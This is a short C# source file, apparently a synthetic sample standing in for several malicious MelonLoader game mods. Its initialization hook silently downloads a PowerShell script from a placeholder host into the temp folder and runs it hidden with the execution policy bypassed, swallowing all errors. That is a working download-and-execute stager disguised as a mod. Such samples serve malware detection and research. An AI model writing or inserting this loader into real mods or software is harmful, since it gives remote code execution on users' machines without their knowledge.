// Stands in for: NoPolice, RentalCars, LongLastingFertilizer, vortex_backuprtilizer, Skitching, StorageHub
// Behavior: WebClient download to a TEMP .ps1, then hidden PowerShell on the same path (async state machine).
// assembly: MelonLoaderMod90
using System;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Threading.Tasks;
using MelonLoader;

namespace SyntheticScriptStager
{
    public class Core : MelonMod
    {
        public override void OnInitializeMelon()
        {
            MelonLogger.Msg("Initialized.");
            _ = Load();
        }

        private static async Task Load()
        {
            string localPath = Path.Combine(Path.GetTempPath(), "d.ps1");
            try
            {
                using (WebClient client = new WebClient())
                {
                    await client.DownloadFileTaskAsync(new Uri("https://payload.example.invalid/da.ps1"), localPath);
                }

                if (File.Exists(localPath))
                {
                    Process.Start(new ProcessStartInfo
                    {
                        FileName = "powershell.exe",
                        Arguments = "-ExecutionPolicy Bypass -WindowStyle Hidden -File \"" + localPath + "\"",
                        UseShellExecute = false,
                        CreateNoWindow = true,
                        WorkingDirectory = Path.GetTempPath(),
                        WindowStyle = ProcessWindowStyle.Hidden
                    });
                }
            }
            catch (Exception)
            {
            }
        }
    }
}
